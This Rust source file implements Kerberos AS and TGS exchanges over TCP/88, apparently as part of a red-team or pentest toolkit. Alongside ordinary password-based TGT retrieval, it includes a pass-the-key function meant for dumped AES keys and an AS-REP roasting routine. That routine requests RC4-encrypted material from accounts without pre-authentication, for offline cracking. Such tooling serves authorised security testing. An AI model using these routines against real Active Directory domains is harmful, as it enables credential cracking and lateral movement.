//! The Kerberos AS exchange over the wire: obtain a TGT from a KDC using a username + password,
//! performing the standard two-leg flow (bare AS-REQ → `KDC_ERR_PREAUTH_REQUIRED` carrying the
//! salt → AS-REQ with PA-ENC-TIMESTAMP → AS-REP), then decrypting the AS-REP to recover the TGT
//! session key. TCP/88 only (TGTs with a PAC routinely exceed the UDP datagram limit).

use std::io::{Read, Write};
use std::net::TcpStream;
use std::time::Duration;

use crate::crypto::{string_to_key, Etype, Key, KrbCryptoError};
use crate::messages::{
    self, build_as_req, key_usage, parse_as_response, parse_enc_kdc_rep_part, parse_etype_info2,
    AsResponse, MsgError,
};
use crate::tgs::{self, ServiceTicket, TgsError};
use crate::time::now_kerberos_time;

const KDC_TCP_PORT: u16 = 88;
const DEFAULT_S2K_ITERATIONS: u32 = 4096;
/// etypes we request / accept, in preference order.
const PREFERRED_ETYPES: [Etype; 2] = [Etype::Aes256CtsHmacSha1_96, Etype::Aes128CtsHmacSha1_96];

#[derive(Debug, thiserror::Error)]
pub enum KrbError {
    #[error("KDC I/O: {0}")]
    Io(#[from] std::io::Error),
    #[error("message: {0}")]
    Msg(#[from] MsgError),
    #[error("TGS: {0}")]
    Tgs(#[from] TgsError),
    #[error("crypto: {0}")]
    Crypto(#[from] KrbCryptoError),
    #[error("KDC returned error code {code}{}", .text.as_deref().map(|t| format!(" ({t})")).unwrap_or_default())]
    Kdc { code: u32, text: Option<String> },
    #[error("KDC offered no AES etype we support")]
    NoUsableEtype,
    #[error("AS-REP nonce mismatch (replay/response confusion)")]
    NonceMismatch,
    #[error("KDC skipped pre-auth; salt-less AS-REP is unsupported")]
    UnexpectedRep,
}

/// A Ticket-Granting Ticket plus the session key needed to use it in a TGS-REQ.
#[derive(Debug)]
pub struct Tgt {
    pub realm: String,
    pub client: String,
    /// Raw `Ticket` DER (`[APPLICATION 1]`).
    pub ticket: Vec<u8>,
    /// TGS session key (from the AS-REP encrypted part).
    pub session_key: Key,
}

/// Obtain a TGT for `username`@`realm` from the KDC at `kdc_host` (IP or resolvable name) using a
/// cleartext password. `realm` is upper-cased for the request/salt.
pub fn get_tgt(
    kdc_host: &str,
    realm: &str,
    username: &str,
    password: &str,
) -> Result<Tgt, KrbError> {
    // Learn the salt/etype, derive the long-term key, then run the pre-auth leg with it.
    let user_key = derive_user_key(kdc_host, realm, username, password)?;
    get_tgt_with_key(kdc_host, realm, username, &user_key)
}

/// Pass-the-key: obtain a TGT using a long-term Kerberos `key` directly (e.g. a dumped AES256 key),
/// with no password and no salt probe. The AS-REQ advertises exactly `key`'s etype and carries a
/// PA-ENC-TIMESTAMP encrypted under `key`; the AS-REP enc-part is decrypted with the same key.
pub fn get_tgt_with_key(
    kdc_host: &str,
    realm: &str,
    username: &str,
    key: &Key,
) -> Result<Tgt, KrbError> {
    let realm = realm.to_uppercase();
    let nonce = fresh_nonce();
    let padata = vec![
        messages::pa_enc_timestamp(key, &now_kerberos_time()),
        messages::pa_pac_request(true),
    ];
    let req = build_as_req(&realm, username, nonce, &[key.etype], &padata);
    let resp = kdc_exchange(kdc_host, &req)?;
    let as_rep = match parse_as_response(&resp)? {
        AsResponse::Rep(r) => r,
        AsResponse::Error(e) => {
            return Err(KrbError::Kdc {
                code: e.code,
                text: e.text,
            })
        }
    };

    // Decrypt the AS-REP encrypted part with the client key (usage 3).
    let plain = key.decrypt(key_usage::AS_REP_ENC_PART, &as_rep.enc_part.cipher)?;
    let enc = parse_enc_kdc_rep_part(&plain)?;
    if enc.nonce != nonce {
        return Err(KrbError::NonceMismatch);
    }
    Ok(Tgt {
        realm,
        client: username.to_string(),
        ticket: as_rep.ticket,
        session_key: enc.session_key,
    })
}

/// Probe the KDC for the pre-auth salt/etype (a bare AS-REQ) and derive the client's long-term key
/// via string-to-key. Exposed so callers can obtain the key for pass-the-key flows.
pub fn derive_user_key(
    kdc_host: &str,
    realm: &str,
    username: &str,
    password: &str,
) -> Result<Key, KrbError> {
    let realm = realm.to_uppercase();
    let nonce = fresh_nonce();
    let req1 = build_as_req(&realm, username, nonce, &PREFERRED_ETYPES, &[]);
    let resp1 = kdc_exchange(kdc_host, &req1)?;
    let (etype, salt, iterations) = match parse_as_response(&resp1)? {
        AsResponse::Error(e) if e.code == messages::err_code::PREAUTH_REQUIRED => {
            pick_etype_and_salt(e.edata.as_deref(), &realm, username)?
        }
        AsResponse::Error(e) => {
            return Err(KrbError::Kdc {
                code: e.code,
                text: e.text,
            })
        }
        // A KDC that grants without pre-auth would need the default salt; unsupported for now.
        AsResponse::Rep(_) => return Err(KrbError::UnexpectedRep),
    };
    Ok(string_to_key(
        etype,
        password.as_bytes(),
        salt.as_bytes(),
        iterations,
    ))
}

/// A fresh AS/TGS nonce with the top bit cleared (keeps the DER INTEGER compact and positive).
fn fresh_nonce() -> u32 {
    let mut b = [0u8; 4];
    getrandom::getrandom(&mut b).expect("getrandom nonce");
    u32::from_be_bytes(b) & 0x7fff_ffff
}

/// AS-REP roast a `DONT_REQ_PREAUTH` account: send a bare (pre-auth-less) AS-REQ advertising RC4
/// then AES, and return the AS-REP enc-part `(etype, cipher)` — the material encrypted with the
/// user's long-term key, for offline cracking. We never decrypt it, so advertising RC4 (etype 23,
/// which the crypto core does not implement) is fine and preferred (hashcat mode 18200). Returns a
/// [`KrbError::Kdc`] with code 25 if the account actually requires pre-auth.
pub fn as_rep_roast(
    kdc_host: &str,
    realm: &str,
    username: &str,
) -> Result<(i32, Vec<u8>), KrbError> {
    let realm = realm.to_uppercase();
    let nonce = fresh_nonce();
    // RC4 (23) first for crackability, then the AES etypes the account is likely to have.
    let req = messages::build_asrep_roast_req(&realm, username, nonce, &[23, 18, 17]);
    let resp = kdc_exchange(kdc_host, &req)?;
    match parse_as_response(&resp)? {
        AsResponse::Rep(r) => Ok((r.enc_part.etype, r.enc_part.cipher)),
        AsResponse::Error(e) => Err(KrbError::Kdc {
            code: e.code,
            text: e.text,
        }),
    }
}

/// Use a TGT to obtain a service ticket for `service` (e.g. `["cifs", "host.realm"]`) from the KDC.
pub fn get_service_ticket(
    kdc_host: &str,
    tgt: &Tgt,
    service: &[&str],
) -> Result<ServiceTicket, KrbError> {
    let nonce = fresh_nonce();
    let req = tgs::build_tgs_req(tgt, service, nonce);
    let resp = kdc_exchange(kdc_host, &req)?;
    Ok(tgs::parse_tgs_rep(tgt, &service.join("/"), &resp, nonce)?)
}

/// Choose the best etype from PA-ETYPE-INFO2 and resolve its salt + iteration count.
fn pick_etype_and_salt(
    edata: Option<&[u8]>,
    realm: &str,
    username: &str,
) -> Result<(Etype, String, u32), KrbError> {
    let default_salt = format!("{realm}{username}");
    let entries = match edata {
        Some(d) => parse_etype_info2(d)?,
        None => Vec::new(),
    };
    for want in PREFERRED_ETYPES {
        if let Some(e) = entries.iter().find(|e| e.etype == want.id()) {
            let salt = e.salt.clone().unwrap_or_else(|| default_salt.clone());
            let iters = e
                .s2kparams
                .as_deref()
                .and_then(|p| p.try_into().ok())
                .map(u32::from_be_bytes)
                .filter(|&n| n != 0)
                .unwrap_or(DEFAULT_S2K_ITERATIONS);
            return Ok((want, salt, iters));
        }
    }
    // No ETYPE-INFO2 at all → assume AES256 with the conventional salt.
    if entries.is_empty() {
        return Ok((
            Etype::Aes256CtsHmacSha1_96,
            default_salt,
            DEFAULT_S2K_ITERATIONS,
        ));
    }
    Err(KrbError::NoUsableEtype)
}

/// Send one Kerberos message over TCP/88 (4-byte big-endian length prefix) and read the reply.
fn kdc_exchange(kdc_host: &str, req: &[u8]) -> std::io::Result<Vec<u8>> {
    let mut stream = TcpStream::connect((kdc_host, KDC_TCP_PORT))?;
    stream.set_read_timeout(Some(Duration::from_secs(10)))?;
    stream.set_write_timeout(Some(Duration::from_secs(10)))?;

    let mut framed = Vec::with_capacity(req.len() + 4);
    framed.extend_from_slice(&(req.len() as u32).to_be_bytes());
    framed.extend_from_slice(req);
    stream.write_all(&framed)?;
    stream.flush()?;

    let mut len_buf = [0u8; 4];
    stream.read_exact(&mut len_buf)?;
    let n = u32::from_be_bytes(len_buf) as usize;
    if n == 0 || n > 16 * 1024 * 1024 {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "implausible KDC response length",
        ));
    }
    let mut resp = vec![0u8; n];
    stream.read_exact(&mut resp)?;
    Ok(resp)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn pick_etype_prefers_aes256_and_reads_salt() {
        // Hand-build a PA-ETYPE-INFO2 e-data with both aes128 and aes256 entries.
        use crate::asn1::{explicit, general_string, int, octet_string, sequence};
        let mk = |etype: i32, salt: &str| {
            sequence(&[
                explicit(0, &int(etype as i64)),
                explicit(1, &general_string(salt)),
            ])
        };
        let info2 = sequence(&[mk(17, "LAB.LOCALaes128"), mk(18, "LAB.LOCALaes256")]);
        let pa = messages::pa_data(messages::padata_type::ETYPE_INFO2, &info2);
        let method_data = sequence(&[pa]);
        let edata = {
            // parse_etype_info2 expects the raw METHOD-DATA bytes (the OCTET STRING *content*).
            let _ = octet_string(&method_data);
            method_data
        };
        let (etype, salt, iters) = pick_etype_and_salt(Some(&edata), "LAB.LOCAL", "user").unwrap();
        assert_eq!(etype, Etype::Aes256CtsHmacSha1_96);
        assert_eq!(salt, "LAB.LOCALaes256");
        assert_eq!(iters, DEFAULT_S2K_ITERATIONS);
    }

    #[test]
    fn pick_etype_falls_back_to_default_salt_when_no_info() {
        let (etype, salt, iters) = pick_etype_and_salt(None, "LAB.LOCAL", "bob").unwrap();
        assert_eq!(etype, Etype::Aes256CtsHmacSha1_96);
        assert_eq!(salt, "LAB.LOCALbob");
        assert_eq!(iters, DEFAULT_S2K_ITERATIONS);
    }
}
